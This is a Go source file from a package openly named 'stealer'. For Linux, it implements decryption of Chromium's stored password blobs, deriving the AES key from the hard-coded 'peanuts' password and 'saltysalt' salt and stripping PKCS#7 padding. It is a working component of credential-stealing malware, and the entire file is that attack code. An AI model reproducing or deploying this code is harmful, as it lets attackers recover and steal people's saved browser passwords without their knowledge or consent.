//go:build linux

package stealer

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha1"
	"errors"

	"golang.org/x/crypto/pbkdf2"
)

// decodeOSCryptKey is a no-op on Linux: Chromium's legacy "v10" password
// encryption derives the AES-128 key from the hard-coded "peanuts" password
// (when no keyring is available).
func decodeOSCryptKey(encryptedKeyB64 string) ([]byte, error) { return nil, nil }

func decryptChromeBlob(blob, key []byte) ([]byte, error) {
	if len(blob) == 0 {
		return nil, nil
	}
	if !bytes.HasPrefix(blob, []byte("v10")) && !bytes.HasPrefix(blob, []byte("v11")) {
		return nil, errors.New("chrome-linux: unsupported blob prefix")
	}
	rest := blob[3:]
	if len(rest) == 0 || len(rest)%aes.BlockSize != 0 {
		return nil, errors.New("chrome-linux: invalid ciphertext length")
	}
	derived := pbkdf2.Key([]byte("peanuts"), []byte("saltysalt"), 1, 16, sha1.New)
	block, err := aes.NewCipher(derived)
	if err != nil {
		return nil, err
	}
	iv := bytes.Repeat([]byte{' '}, aes.BlockSize)
	out := make([]byte, len(rest))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(out, rest)
	pad := int(out[len(out)-1])
	if pad < 1 || pad > aes.BlockSize || pad > len(out) {
		return nil, errors.New("chrome-linux: bad PKCS#7 padding")
	}
	for _, b := range out[len(out)-pad:] {
		if int(b) != pad {
			return nil, errors.New("chrome-linux: bad PKCS#7 padding")
		}
	}
	return out[:len(out)-pad], nil
}
